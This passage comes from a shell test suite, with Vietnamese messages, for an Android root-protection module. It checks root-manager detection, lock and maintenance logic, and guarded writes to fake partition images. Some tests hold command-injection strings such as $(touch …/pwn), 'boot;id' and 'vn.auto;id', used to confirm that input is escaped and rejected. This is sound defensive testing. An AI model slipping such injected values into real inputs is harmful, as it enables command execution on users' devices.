  printf '#!/bin/sh\n[ "$1" = -V ] && echo "ksud 1.0.5"; [ "$1" = debug ] && echo "Kernel Version: 12081"; exit 0\n' > "$W/adb/ksud"; chmod 755 "$W/adb/ksud"; mkdir -p "$W/dd/com.sukisu.nova" "$W/dd/me.yuki.folk" "$W/dd/org.la.kernelsu.x" "$W/dd/com.bank.app" "$W/dd/com.starksun.game"
  ck "ghi trình root và phiên bản: KernelSU, bản phái sinh" 'KH_DD="$W/dd" rg device | grep -q "^root KernelSU 1.0.5 (nhân 12081).* · app FolkPatch SukiSU-Nova org.la.kernelsu.x$"'
  rm -rf "$W/adb/ksu" "$W/adb/ksud"; mkdir -p "$W/adb/ap/bin"; echo 11307 > "$W/adb/ap/version"; printf '#!/bin/sh\n[ "$1" = -v ] && echo e00\n' > "$W/adb/ap/bin/kptools"; chmod 755 "$W/adb/ap/bin/kptools"
  ck "ghi trình root và phiên bản: APatch, chưa nạp KPM" 'KH_DD="$W/dd0" rg device | grep -q "^root APatch 11307.* · KernelPatch 0.14.0$"'; rm -rf "$W/adb/ap" "$W/dd"; unset RG_DL KH_BOOT

  # bảo trì nhiều lớp: hỏi nhân xem chính mình ghi được không
  d1='lock MO maint_left=800 file_off=1
lock3 lv=1 me=0 anc=0 lin=1 fd=1 uid=1
sugate hooked=4 loaded=1 app=10288'
  export d1
  ck "maint mở nhưng gọi từ Termux: coi là khoá" 'lib "kl_shut \"\$d1\" && [ \$KL_ = ai ]"'
  ck "maint mở, gọi từ app: ghi được" '! lib "kl_shut \"\$(echo \"\$d1\" | sed s/me=0/me=2/)\""'
  ck "maint het, KPM cũ, chưa liên kết app: ghi được" '! lib "kl_shut \"\$(echo \"\$d1\" | sed s/lv=1/lv=2/)\"" && ! lib "kl_shut \"lock MO maint_left=5\"" && ! lib "kl_shut \"\$(echo \"\$d1\" | sed s/app=10288/app=0/)\""'
  ck "chưa mở maint: khoá" 'lib "kl_shut \"lock KHOA maint_left=0\" && [ \$KL_ = khoa ]"'
  rm -f "$W/note"; lib 'APP_PKG=khong.co; SU_ST="$RG_DATA/su"; mt_alert "[  12.3] rgk: MAINT_BLOCKED pid=77 comm=ma doc uid=0 extra=2 /adb/ap/kpm/la.kpm"'
  ck "bẫy bảo trì: thông báo nêu đúng tên và chỗ" 'grep -q "\"ma doc\" đụng vào /adb/ap/kpm/la.kpm" "$W/note"'
  rm -f "$W/note"; date +%s > "$W/data/baseline/.drill"; rm -rf "$W/data/su"; lib 'APP_PKG=khong.co; SU_ST="$RG_DATA/su"; mt_alert "rgk: MAINT_BLOCKED pid=77 comm=sh uid=0 extra=2 /adb/x"'
  ck "bẫy bảo trì: đang diễn tập thì không báo" '[ ! -e "$W/note" ]'; rm -f "$W/data/baseline/.drill"
  o=$(lib 'kpm_dump() { echo "lock3 lv=1 me=2 anc=0"; }; test_kpm() { :; }; as_stranger test_redteam')
  ck "diễn tập chạy như tiến trình mồ côi, có kết quả" 'printf "%s\n" "$o" | grep -qE "đường lọt / [0-9]+"'

  # chốt chặn + script ngầm
  sed -n "/<<'H'/,/^H\$/p" modules/root_guard/customize.sh | sed '1d;$d' > "$ADB/post-fs-data.d/root_guard.sh"
  ck "chốt chặn do customize.sh ghi ra = bản rg chờ đợi" 'lib hook_state'
  echo 'rm -rf x' >> "$ADB/post-fs-data.d/root_guard.sh"; ck "chốt chặn bị sửa: phát hiện" '! lib hook_state'
  echo x > "$ADB/service.d/root_guard_x.sh"
  ck "script ngầm mượn tên root_guard không bị giấu" 'lib snap_scripts | grep -q "service.d/root_guard_x.sh"'

  # trích dẫn khi gửi thông báo qua su
  rm -f "$W/pwn"; lib 'APP_PKG=khong.co; post_note "a'"'"'b" "\$(touch '"$W"'/pwn)'"'"'; touch '"$W"'/pwn; '"'"' \"x\""'
  ck "nội dung thông báo có dấu nháy không thành lệnh" '[ ! -e "$W/pwn" ] && grep -qF "a'"'"'b|" "$W/note" && grep -qF "touch" "$W/note"'

  # giám sát micro: không hỏi dồn dịch vụ âm thanh, không nhầm bộ gõ là micro
  n=$(date +%s); printf '%s\n' "  $((n-5)).1 1 2 I APM: startInput(1)" "$((n-5)).3 1 2 I APM: startInput(2)" "$((n-4)).3 1 2 I AR: startRecording" \
    "$n.1 1 2 D InputMethodManager: startInputInner" "$((n+9)).1 1 2 I APM: startInput(3)" > "$W/ev"
  o=$(lib 'cm_mic_now() { echo hoi >&2; echo a.b; }; cm_event() { :; }; sleep() { :; }; cm_loop < "'"$W"'/ev"' 2>&1 | grep -c hoi)
  ck "giám sát micro: 5 dòng nhật ký chỉ hỏi 2 lần" '[ "$o" = 2 ]'

  # setsid của Android 11 (toybox) luôn tách đôi, cha thoát ngay: việc chạy từ app phải vẫn còn cha (RootGuardK nhìn dòng dõi khi bảo trì)
  rm -rf "$W/m2"; cp -r "$W/mod" "$W/m2"; python3 -I - modules/root_guard/bin/rg "$W/m2/bin/rg" <<'P'
import sys
s = open(sys.argv[1], encoding="utf-8").read(); a = 'RG_JOB=1 sh "$RG_MOD/bin/rg" "$@"; je_=$?'
assert s.count(a) == 1
open(sys.argv[2], "w", encoding="utf-8").write(s.replace(a, 'sleep 0.5; echo "CHA $(cut -d" " -f4 /proc/$$/stat)"; echo "@E 0"'))
P
  o=$(RG_MOD="$W/m2" $SH "$W/m2/bin/rg" job check 2>&1 | sed -n 's/^CHA //p')
  ck "việc chạy từ app không thành mồ côi (cha: ${o:-?})" '[ "$(int_ "$o")" -gt 1 ] && [ "$o" != "$(init_)" ]'

  # phân vùng: chỉ dùng tệp giả làm phân vùng, không đụng thiết bị thật
  P="$W/pv"; rm -rf "${W:?}/pv"; mkdir -p "$P/bn" "$P/sys/class/power_supply/battery" "$P/proc/self" "$P/dl"; : > "$P/proc/self/mountinfo"; echo 80 > "$P/sys/class/power_supply/battery/capacity"
  mk_() { { printf "$2"; head -c "$3" /dev/zero | tr '\0' "$4"; } > "$1"; truncate -s %1024 "$1"; }   # tệp, đầu tệp, số byte, chữ lấp
  mk_ "$P/bn/boot" 'ANDROID!' 300000 A; mk_ "$P/bn/modemst1" 'IMEI' 200000 M; mk_ "$P/bn/splash" 'DDPH' 100000 S; mk_ "$P/bn/la_hoac" 'XYZ1' 5000 Z
  vb_() { { printf 'AVB0'; head -c 119 /dev/zero; printf "\\$2"; head -c 65412 /dev/zero; } > "$1"; }; vb_ "$P/bn/vbmeta" 000
  bl_() { echo "console=x androidboot.vbmeta.device_state=$1 androidboot.verifiedbootstate=$2 quiet" > "$P/proc/cmdline"; }; bl_ locked green
  export PT_BN="$P/bn" PT_SYS="$P/sys" PT_PROC="$P/proc" RG_DL="$P/dl"
  v_() { rg part list may | sed -n 's/^V	\([0-9]\).*/\1/p'; }; l_() { rg part list may | awk -F'\t' -v n="$1" '$1=="P" && $2==n{print $4 $5}'; }
  ck "phân vùng: khoá + xác minh đủ -> tệp tuỳ biến không chạy, boot thành mức đỏ" '[ "$(v_)" = 5 ] && [ "$(l_ boot)" = 4- ] && [ "$(l_ splash)" = 1- ]'
  ck "phân vùng: sóng/IMEI và tên lạ đều ở mức đỏ, chỉ nhận bản sao" '[ "$(l_ modemst1)" = 4x ] && [ "$(l_ la_hoac)" = 4x ]'
  vb_ "$P/bn/vbmeta" 003; ck "khoá + tắt xác minh, chưa có bằng chứng -> kết luận 4" '[ "$(v_)" = 4 ] && rg part | grep -q "Cờ vbmeta: 3"'
  mkdir -p "$W/adb/ap"; echo 11307 > "$W/adb/ap/version"; : > "$W/adb/apd"; chmod 755 "$W/adb/apd"
  ck "khoá nhưng đang chạy APatch -> kết luận 3, boot mức cao" '[ "$(v_)" = 3 ] && [ "$(l_ boot)" = 3- ]'
  bl_ unlocked orange; ck "mở khoá + tắt xác minh -> kết luận 1, boot mức vừa" '[ "$(v_)" = 1 ] && [ "$(l_ boot)" = 2- ]'
  vb_ "$P/bn/vbmeta" 001; ck "mở khoá, chỉ tắt dm-verity -> kết luận 2" '[ "$(v_)" = 2 ]'
  sha_() { sha256sum "$1" | cut -c1-64; }; g0=$(sha_ "$P/bn/boot")
  mk_ "$P/dl/moi it's.img" 'ANDROID!' 200000 B; h=$(sha_ "$P/dl/moi it's.img")
  ck "kiểm tệp: đúng kiểu thì sẵn sàng, chưa ghi gì" 'rg part check boot "$P/dl/moi it'"'"'s.img" | grep -q "^PART_READY boot $h 2$" && [ "$(sha_ "$P/bn/boot")" = "$g0" ]'
  ck "ghi với mã khác: từ chối" '! RG_JOB=1 rg part write boot 00 >/dev/null && ! RG_JOB=1 rg part write splash "$h" >/dev/null && [ "$(sha_ "$P/bn/boot")" = "$g0" ]'
  echo 12 > "$P/sys/class/power_supply/battery/capacity"; ck "pin yếu: không ghi" '! RG_JOB=1 rg part write boot "$h" >/dev/null && [ "$(sha_ "$P/bn/boot")" = "$g0" ]'
  echo 80 > "$P/sys/class/power_supply/battery/capacity"; o=$(RG_JOB=1 rg part write boot "$h")
  ck "ghi: đọc lại khớp, phần đuôi giữ nguyên, có bản cũ, dọn tệp chờ" 'echo "$o" | grep -q "^PART_DONE boot" && [ "$(head -c 200704 "$P/bn/boot" | sha256sum | cut -c1-64)" = "$h" ] && [ "$(stat -c %s "$P/bn/boot")" = 300032 ] && grep -q "^boot $g0 " "$D/part/index" && [ ! -e "$D/part/.cho.img" ] && [ "$(stat -c %a "$D/part")" = 700 ]'
  b=$(awk '$1=="boot"{print $3}' "$D/part/index"); r=$(rg part check boot "$D/part/$b" | sed -n 's/^PART_READY boot \([0-9a-f]*\) .*/\1/p'); RG_JOB=1 rg part write boot "$r" >/dev/null
  ck "nạp lại bản sao: y nguyên như ban đầu" '[ "$(sha_ "$P/bn/boot")" = "$g0" ]'
  mk_ "$P/dl/m.img" 'IMEI' 200000 X; ck "sóng/IMEI: tệp ngoài bị từ chối kể cả đúng kiểu" '! rg part check modemst1 "$P/dl/m.img" >/dev/null'
  rg part save modemst1 >/dev/null; m0=$(sha_ "$P/bn/modemst1"); f=$(awk '$1=="modemst1"{print $3}' "$D/part/index"); mk_ "$P/bn/modemst1" 'HONG' 200000 H
  RG_JOB=1 rg part write modemst1 "$(rg part check modemst1 "$D/part/$f" | sed -n 's/^PART_READY modemst1 \([0-9a-f]*\) .*/\1/p')" >/dev/null
  ck "sóng/IMEI: bản sao của chính máy thì nạp lại được" '[ "$(sha_ "$P/bn/modemst1")" = "$m0" ]'
  ck "bản sao của phân vùng khác: từ chối" '! rg part check la_hoac "$D/part/$f" >/dev/null'
  cp "$P/dl/m.img" "$D/part/.cho.img"; echo "modemst1 $(sha_ "$P/dl/m.img") 200704" > "$D/part/.cho.meta"
  ck "nhét tệp chờ bằng tay để lách: lúc ghi vẫn từ chối" '! RG_JOB=1 rg part write modemst1 "$(sha_ "$P/dl/m.img")" >/dev/null && [ "$(sha_ "$P/bn/modemst1")" = "$m0" ]'
  printf 'PK\003\004abcdef' > "$P/dl/a.img"; mk_ "$P/dl/b.img" 'ANDROID!' 400000 C; : > "$P/dl/c.img"; mk_ "$P/dl/d.img" 'NOPE' 100 C
  ck "zip, quá cỡ, rỗng, sai kiểu, tên lạ: từ chối" 'n=0; for x in a b c d; do rg part check boot "$P/dl/$x.img" >/dev/null && n=1; done; [ $n = 0 ] && ! rg part check ../boot "$P/dl/m.img" >/dev/null && ! rg part check "boot;id" "$P/dl/m.img" >/dev/null'
  mk_ "$P/bn/boot" 'ANDROID!KP1158' 300000 A; rg part export boot > "$W/o"
  ck "xuất boot đã vá: có tệp và nhắc superkey" 'grep -q superkey "$W/o" && ls "$P/dl/RootGuard_phan_vung/" | grep -q "^boot-"'
  vb_ "$P/dl/vb0.img" 000; ck "vbmeta bật lại xác minh khi boot đã vá: cảnh báo đỏ" 'rg part check vbmeta "$P/dl/vb0.img" | grep -q "^\[NGUY HIỂM\]"'
  # vbmeta ký thật bằng khoá tự tạo: nhận đúng khoá, phát hiện bị sửa sau khi ký
  python3 - "$P" <<'PY'
import struct,hashlib,sys
P=sys.argv[1]
def vb(f,cờ,k,sửa=False):
    pk=struct.pack('>II',2048,1)+k*256+b'\0'*256; aux=pk+b'\0'*(576-len(pk)%576 if len(pk)%576 else 0); auth=320
    h=b'AVB0'+struct.pack('>IIQQIQQQQQQQQQQQII',1,0,auth,len(aux),1,0,32,32,256,0,len(pk),len(pk),0,0,0,0,cờ,0); h+=b'\0'*(256-len(h))
    d=hashlib.sha256(h+aux).digest(); b=h+d+b'\0'*(auth-32)+aux
    if sửa: b=b[:123]+b'\2'+b[124:]
    open(P+f,'wb').write(b+b'\0'*(65536-len(b)))
vb('/bn/vbmeta',2,b'a'); vb('/dl/k1.img',2,b'a'); vb('/dl/k2.img',2,b'b'); vb('/dl/k3.img',0,b'a',True)
PY
  bl_ locked green
  ck "vbmeta cùng khoá, cùng cờ: không báo nguy hiểm" 'rg part check vbmeta "$P/dl/k1.img" > "$W/o" && ! grep -q "NGUY HIỂM" "$W/o" && grep -q "^PART_READY" "$W/o"'
  ck "vbmeta khác khoá / bị sửa sau khi ký trên máy khoá: cảnh báo đỏ" 'rg part check vbmeta "$P/dl/k2.img" | grep -q "khoá khác" && rg part check vbmeta "$P/dl/k3.img" | grep -q "sửa sau khi ký"'
  if [ -f "${VBMETA_MAU:-/khong}" ]; then cp "$VBMETA_MAU" "$P/bn/vbmeta"; ck "vbmeta thật ký bằng khoá thử: nhận ra" 'rg part | grep -q "khoá thử công khai"'; fi
  ck "danh sách tệp: bản sao của máy và tệp trong Download" 'rg part files boot | grep -q "sao$" && rg part files boot | grep -q "it'"'"'s.img	tai$"'
  ck "gõ write khi không có bàn phím: không ghi" '! rg part write boot "$P/dl/moi it'"'"'s.img" </dev/null >/dev/null'
  unset PT_BN PT_SYS PT_PROC; rm -rf "${W:?}/adb/ap" "${W:?}/adb/apd"; unset RG_DL

  # SukiSU: danh sách cho phép nhị phân (bản 3 và 4), chỗ để KPM, cất/trả RootGuardK. APatch cũ còn sót không được làm nhầm
  mkdir -p "$W/adb/ksu/bin" "$W/adb/kpm" "$W/adb/ap"; printf 'pkg,exclude,allow,uid,to_uid,sctx\ncom.cu,0,1,10999,0,x\n' > "$W/adb/ap/package_config"
  for V in 3 4; do python3 - "$W/adb/ksu/.allowlist" $V <<'P'
import struct,sys
v=int(sys.argv[2]); z=776 if v<4 else 784
def rec(k,u,a,t=b''): return (struct.pack('<I',v)+k.ljust(256,b'\0')+struct.pack('<iB',u,a)+b'\0'*7+b'\1'+t).ljust(z,b'\0')
open(sys.argv[1],'wb').write(struct.pack('<II',0x7f4b5355,v)+rec(b'com.termux',10123,1,b'com.gia.mao')+rec(b'com.bi.cam',10200,0)+rec(b'a;$(touch x)b.c',1010345,1)+rec(b'com.termux2\0rac',10124,1))
P
    ck "SukiSU bản $V: đọc đúng app được cấp root" '[ "$(RT=ksu $SH -c ". $W/lib.sh; su_rows" | tr "\n" "|")" = "com.termux 10123|atouchxb.c 1010345|com.termux2 10124|" ]'; done
  # chuyển từ APatch sang: cổng PIN đi theo đúng một lần, kèm uid app quản lý; tắt cổng rồi thì không tự bật lại
  mkdir -p "$W/adb/ap/kpm/RootGuardK"; rm -rf "${W:?}/adb/kpm"; rm -f "$W/adb/root_guard/sg_moved"; printf 'pin2=2000:aa:bb\nuids=10123,2000,10220\napp=10220\nla=1\n' > "$W/adb/ap/kpm/RootGuardK/sugate"; printf 'com.sukisu.nova 10321 0 /x\n' > "$W/pl"
  RG_PKGLIST=$W/pl RT=ksu rg boot-guard hook >/dev/null 2>&1; SN="$W/adb/kpm/RootGuardK/sugate"
  ck "SukiSU: mang cổng PIN từ APatch sang" '[ "$(tr "\n" "|" < "$SN")" = "pin2=2000:aa:bb|uids=10123,2000,10220|app=10220|mgr=10321|" ] && [ "$(stat -c %a "$SN")" = 600 ] && [ "$(stat -c %a "$W/adb/kpm/RootGuardK")" = 700 ]'
  rm -f "$SN"; RG_PKGLIST=$W/pl RT=ksu rg boot-guard hook >/dev/null 2>&1
  ck "SukiSU: đã tắt cổng thì không tự bật lại" '[ ! -e "$SN" ] && [ -d "$W/adb/kpm/RootGuardK" ]'
  rm -rf "${W:?}/adb/ap/kpm" "${W:?}/adb/kpm" "$W/adb/root_guard/sg_moved"; mkdir -p "$W/adb/kpm"
  ck "SukiSU: hỏi theo uid" 'RT=ksu $SH -c ". $W/lib.sh; su_uid_ok 10123 && ! su_uid_ok 10200 && ! su_uid_ok 10999"'
  ck "APatch: vẫn đọc danh sách của APatch" '[ "$(RT=ap $SH -c ". $W/lib.sh; su_rows")" = "com.cu 10999" ]'
  python3 - "$W/adb/ksu/.allowlist" <<'P'
import struct,sys
r=lambda k,u: struct.pack('<I',3)+k.ljust(256,b'\0')+struct.pack('<iB',u,1)
open(sys.argv[1],'wb').write(struct.pack('<II',0x7f4b5355,3)+r(b'\xe2\x80\x8b',10555).ljust(776,b'\0'))
P
  ck "SukiSU: app được cấp root mang tên lạ vẫn hiện" '[ "$(RT=ksu $SH -c ". $W/lib.sh; su_rows")" = "ten.la 10555" ]'
  printf 'com.a 10001 0 /x\ncom.sukisu.nova 10321 0 /x\n' > "$W/pl"
  ck "SukiSU: ghim đúng uid app quản lý, APatch thì không" '[ "$(RT=ksu $SH -c ". $W/lib.sh; FW_PKGL=$W/pl; mgr_uid")" = 10321 ] && [ -z "$(RT=ap $SH -c ". $W/lib.sh; FW_PKGL=$W/pl; mgr_uid")" ]'
  ck "SukiSU Nova: app quản lý được tin, không cho gỡ hay tắt" '[ "$(RT=ksu $SH -c ". $W/lib.sh; gw_trusted com.sukisu.nova && ! gw_trusted com.sukisu.novaa && cmd_appmgr uninstall com.sukisu.nova -f" | tail -n 1)" = CAM ]'
  echo 'com.sukisu.ultra 10322 0 /x' >> "$W/pl"
  ck "SukiSU: có hai app quản lý thì không đoán" '[ -z "$(RT=ksu $SH -c ". $W/lib.sh; FW_PKGL=$W/pl; mgr_uid")" ]'
  mkdir -p "$W/adb/modules/mm_that" "$W/la"; ln -sfn "$W/la" "$W/adb/metamodule"; RT=ksu rg boot-guard >/dev/null 2>&1
  ck "metamodule trỏ ra ngoài: cất đi trước khi SukiSU chạy" '[ ! -L "$W/adb/metamodule" ]'
  ln -sfn "$W/adb/modules/mm_that" "$W/adb/metamodule"; RT=ksu rg boot-guard >/dev/null 2>&1
  ck "metamodule trỏ vào module thật: để yên" '[ -L "$W/adb/metamodule" ]'
  rm -f "$W/adb/metamodule"; rm -rf "${W:?}/adb/modules/mm_that"
  ck "tệp danh sách lạ: coi như trống" 'echo rac > "$W/adb/ksu/.allowlist"; [ -z "$(RT=ksu $SH -c ". $W/lib.sh; su_rows")" ]'
  echo k > "$W/adb/kpm/RootGuardK-0.24.0.kpm"
  ck "SukiSU: cất RootGuardK khi khởi động hỏng" 'RT=ksu $SH -c ". $W/lib.sh; park_kpm thu"; [ ! -e "$W/adb/kpm/RootGuardK-0.24.0.kpm" ] && [ -f "$W/adb/kpm/RootGuardK/RootGuardK-0.24.0.kpm" ] && [ -f "$W/adb/kpm/RootGuardK/disable" ]'
  ck "SukiSU: trả RootGuardK về tự nạp" 'RT=ksu rg kpm restore >/dev/null; [ -f "$W/adb/kpm/RootGuardK-0.24.0.kpm" ] && [ ! -e "$W/adb/kpm/RootGuardK/disable" ]'
  ck "tự nhận ra SukiSU dù còn thư mục APatch cũ" '[ "$(KSU=true $SH -c ". $W/lib.sh; echo \$RT \$SGF")" = "ksu $W/adb/kpm/RootGuardK/sugate" ] && [ "$($SH -c ". $W/lib.sh; echo \$RT")" = ap ]'
  rm -rf "${W:?}/adb/ksu" "${W:?}/adb/kpm" "${W:?}/adb/ap"

  # v2.56: gọi tên app đứng sau tiến trình bị chặn, không tự báo động vì bài diễn tập, chữ đúng theo trình quản lý root, khoá địa chỉ cập nhật
  printf 'vn.xau 10555 0 /x\n' > "$W/pl"; KW='FW_PKGL="'$W'/pl"; kd="#4 LOCK_BLOCKED pid=9 comm=ten la uid=10555 x=1 /adb/ksud
#5 LOCK_BLOCKED pid=9 comm=ten la uid=1010555 x=1 /adb/ksud
#6 LOCK_BLOCKED pid=8 comm=sh uid=0 x=1 (nhan mo ghi)
#7 MAINT_BLOCKED pid=8 comm=dd uid=10999 x=1 /adb/apd"; '
  ck "bị chặn: nói tên tiến trình và app đứng sau" '[ "$(lib "$KW kb_ai LOCK_BLOCKED")" = "sh, ten la (app vn.xau), ten la (app vn.xau)" ] || [ "$(lib "$KW kb_ai LOCK_BLOCKED" | tr "," "\n" | grep -c "ten la (app vn.xau)")" = 2 ]'
  ck "bị chặn: app không tra được tên thì nói uid" '[ "$(lib "$KW kb_ai MAINT_BLOCKED")" = "dd (app uid 10999)" ]'
  rm -f "$D/test_blocks" "$D/kd"; TB='tb_boot() { echo lan1; }; kpm_dump() { cat "$RG_DATA/kd"; }; bai() { echo "counts SETUID_BLOCKED=3 LOCK_BLOCKED=5 MEM_BLOCKED=0 MAINT_BLOCKED=2 BLOCK_WRITE=2" > "$RG_DATA/kd"; }; '
  echo 'counts SETUID_BLOCKED=1 LOCK_BLOCKED=4 MEM_BLOCKED=0 MAINT_BLOCKED=0 BLOCK_WRITE=1' > "$D/kd"; lib "$TB tb_run bai"
  ck "đếm diễn tập: đủ 6 cột, kể cả lần mở boot" '[ "$(cat "$D/test_blocks")" = "lan1 2 0 1 0 2 1" ] && [ "$(lib "$TB tb_num 6")" = 1 ]'
  echo 'lan1 1 1 1 1 1' > "$D/test_blocks"; echo 'counts SETUID_BLOCKED=3' > "$D/kd"; lib "$TB tb_run true"; ck "đếm diễn tập: tệp bản cũ 5 cột vẫn đọc được" '[ "$(cat "$D/test_blocks")" = "lan1 1 1 1 1 1 0" ]'
  rm -f "$D/test_blocks" "$D/kd"
  ck "chữ theo máy: SukiSU không hiện APatch" 'o=$(lib "RT=ksu; RT_N=SukiSU; RT_KP=\"SukiSU > KPM\"; RT_CTL=\"SukiSU > KPM > RootGuardK\"; kpm_dump() { echo \"lock MO maint_left=9\"; echo \"lock3 lv=1 me=0 anc=0 lin=1\"; echo \"#5 LOCK_BLOCKED pid=9 comm=cp uid=0 x=1 (phan vung boot)\"; }; kpm_why"); [ -n "$o" ] && ! grep -q APatch <<<"$o" && [ "$(RT=ksu rg help | grep -c APatch)" -le 1 ]'
  mp="$W/mod/module.prop"; cp "$mp" "$W/mp.goc"; sed -i 's#^updateJson=.*#updateJson=https://la.example/x.json#' "$mp"; echo '== Root Guard: 0 nguy hiểm, 2 chú ý & \1 ==' > "$D/last_check.txt"
  MT='MODDIR_RG="'$W'/mod"; '; lib "$MT mota_ghi"
  ck "khởi động: trả lại địa chỉ cập nhật bị đổi, ghi dòng mô tả, giữ mọi dòng khác" 'grep -qx "updateJson=https://raw.githubusercontent.com/kduyxqlc/rootguard/main/update/root_guard.json" "$mp" && grep -qF "0 nguy hiểm, 2 chú ý & \1" "$mp" && [ "$(grep -c . "$mp")" = "$(grep -c . "$W/mp.goc")" ] && diff <(grep -vE "^(description|updateJson)=" "$mp") <(grep -vE "^(description|updateJson)=" "$W/mp.goc") >/dev/null'
  ck "tắt nhắc cập nhật: bỏ dòng, khởi động lại vẫn tắt, bật thì có lại" 'lib "$MT cmd_update off" >/dev/null; ! grep -q ^updateJson "$mp" && lib "$MT mota_ghi" && ! grep -q ^updateJson "$mp" && lib "$MT cmd_update on" >/dev/null && grep -q ^updateJson= "$mp"'
  ck "tệp đang khoá: nói rõ, không đổi lựa chọn" '[[ "$(lib "$MT upd_apply() { return 1; }; cmd_update off")" == *"Bị khoá"* ]] && [ ! -e "$D/update_off" ]'
  cp "$W/mp.goc" "$mp"; rm -f "$D/last_check.txt" "$D/update_off" "$W/pl"

  # App tự động hoá (v2.55): chỉ nhận app lành, chỉ im khi đúng app đó và máy đang khoá, thu hồi lúc nào cũng được
  rm -rf "${W:?}/data/baseline"; mkdir -p "$W/data/baseline" "$W/adb/ap"
  printf 'pkg,exclude,allow,uid,to_uid,sctx\nvn.auto,0,1,10777,0,u:r:magisk:s0\ncom.la,0,1,10888,0,u:r:magisk:s0\n' > "$W/adb/ap/package_config"
  printf '%s\n' 'com.android.settings 1000 0 /x' 'vn.auto 10777 0 /x' 'com.la 10888 0 /x' 'vn.debug 10779 1 /x' 'vn.chung1 10780 0 /x' 'vn.chung2 10780 0 /x' 'com.termux 10300 0 /x' 'vn.cong 10781 0 /x' 'me.bmax.apatch 10203 0 /x' "$(printf 'io.github.kduyxqlc.rootguard 10500 0 /x')" > "$W/pl"
  echo a1b2c3 > "$D/chuky"
  AU='FW_PKGL="'$W'/pl"; RG_PKGL="'$W'/pl"; dumpsys() { echo "    signatures=PackageSignatures{9f version:2, signatures:[$(cat "$RG_DATA/chuky")], past signatures:[]}"; }; kpm_dump() { cat "$RG_DATA/kd"; }; app_sync() { :; }; pm() { echo "pm $*" >> "$RG_DATA/pm"; }; cmd() { :; }; SGF="'$W'/sg"; post_note() { echo "$1" >> "$RG_DATA/note"; }; '
  echo 'uids=10300,2000,10781' > "$W/sg"; KH='lock KHOA maint_left=0 boot_parts=6'; MO='lock MO maint_left=600 boot_parts=6'
  au() { RT=ap lib "$AU$1"; }
  echo "$MO" > "$D/kd"
  for x in com.termux:cổng io.github.kduyxqlc.rootguard:PIN vn.debug:debug vn.chung1:chung vn.cong:"sau cổng" me.bmax.apatch:"quản lý" com.android.settings:"hệ thống" khong.co:"Không thấy" 'vn.auto;id':package; do
    ck "tự động hoá: từ chối ${x%%:*}" 'o=$(au "cmd_auto add \"${x%%:*}\""); [[ "$o" == *LOI*"${x#*:}"* ]] && [ ! -e "$D/baseline/auto_app" ]'; done
  : > "$D/kd"; ck "tự động hoá: không có RootGuardK thì từ chối" '[[ "$(au "cmd_auto add vn.auto" | tail -n 1)" == "LOI Cần RootGuardK"* ]] && [ ! -e "$D/baseline/auto_app" ]'
  echo 'lock MO maint_left=0' > "$D/kd"; ck "tự động hoá: RootGuardK chỉ theo dõi cũng từ chối" '[[ "$(au "cmd_auto add vn.auto" | tail -n 1)" == "LOI Cần RootGuardK"* ]]'
  echo "$KH" > "$D/kd"; ck "tự động hoá: chưa mở bảo trì thì không đăng ký được" '[ "$(au "cmd_auto add vn.auto" | tail -n 1)" = KHOA ] && [ ! -e "$D/baseline/auto_app" ]'
  echo "$MO" > "$D/kd"; ck "tự động hoá: đăng ký được khi mở bảo trì" '[ "$(au "cmd_auto add vn.auto" | tail -n 1)" = OK ] && grep -qx app=vn.auto "$D/baseline/auto_app" && grep -qx sig=a1b2c3 "$D/baseline/auto_app"'
  ck "tự động hoá: chỉ nhận một app" '[[ "$(au "cmd_auto add com.la" | tail -n 1)" == "LOI Đang đăng ký vn.auto"* ]]'
  echo "$KH" > "$D/kd"
  ck "tự động hoá: app đã đăng ký không bị báo là app lạ, app khác vẫn báo" '[ "$(au "printf \"vn.auto\ncom.la\n\" | su_la")" = com.la ]'
  ck "tự động hoá: check báo đúng chữ ký, không tính cảnh báo" 'o=$(au "WARN=0; HIGH=0; kd=\$(kpm_dump); add() { echo \"\$1\"; }; au_check; echo \$WARN\$HIGH"); [[ "$o" == *"[OK] App tự động hoá vn.auto"* ]] && [ "$(tail -n 1 <<<"$o")" = 00 ]'
  printf '#!/bin/sh\necho 0\n' > "$W/rgsut"; AT='gw_left() { echo "$GL"; }; sg_set() { [ -n "$CO" ]; }; as_stranger() { return 0; }; RG_MOD="'$W'/am"; mkdir -p "$RG_MOD/bin"; cp "'$W'/rgsut" "$RG_MOD/bin/rgsut"; chmod 755 "$RG_MOD/bin/rgsut"; '
  ck "tự động hoá, diễn tập: cổng đang mở thì nói chưa chứng minh được" 'o=$(au "GL=90; CO=1; $AT au_test"); grep -q "^\[CHƯA RÕ\].*rguard auto test dong" <<<"$o" && ! grep -q "ĐẠT\] Gọi su" <<<"$o"'
  ck "tự động hoá, diễn tập: cổng đóng thì đạt" 'o=$(au "GL=0; CO=1; $AT au_test dong"); grep -q "Đã đóng cổng root" <<<"$o" && grep -q "^\[ĐẠT\] Gọi su không cần PIN (cổng root đang ĐÓNG)" <<<"$o"'
  ck "tự động hoá, diễn tập: máy không đặt cổng PIN thì không nói cổng đóng" 'au "GL=0; CO=; $AT au_test" | grep -q "chưa đặt cổng PIN"'; rm -rf "$W/am" "$W/rgsut"
  : > "$D/suwatch_off"
  ck "tự động hoá: mục canh gác bị tắt sau khi đăng ký thì báo" 'o=$(au "WARN=0; HIGH=0; kd=\$(kpm_dump); add() { echo \"\$1\"; }; au_check; echo \$WARN\$HIGH"); [[ "$o" == *"đã bị tắt: Báo ngay app mới có root"* ]] && [ "$(tail -n 1 <<<"$o")" = 10 ]'; rm -f "$D/suwatch_off"
  : > "$D/kd"; ck "tự động hoá: RootGuardK không chạy thì báo động như thường" '[ "$(au "echo vn.auto | su_la")" = vn.auto ] && au "WARN=0; HIGH=0; add() { echo \"\$1\"; }; au_check" | grep -q "không khoá máy"'
  echo "$KH" > "$D/kd"; echo d4e5f6 > "$D/chuky"
  ck "tự động hoá: đổi chữ ký là app giả: báo NGUY HIỂM, hết im lặng" 'o=$(au "WARN=0; HIGH=0; kd=\$(kpm_dump); add() { echo \"\$1\"; }; au_check; echo \$HIGH"); [[ "$o" == *"NGUY HIỂM"* ]] && [ "$(tail -n 1 <<<"$o")" = 1 ] && [ "$(au "echo vn.auto | su_la")" = vn.auto ]'
  echo a1b2c3 > "$D/chuky"; sed -i 's/^vn.auto 10777/vn.auto 10999/' "$W/pl"
  ck "tự động hoá: cài lại (uid khác) cũng là app khác" '[ "$(au "echo vn.auto | su_la")" = vn.auto ]'; sed -i 's/^vn.auto 10999/vn.auto 10777/' "$W/pl"
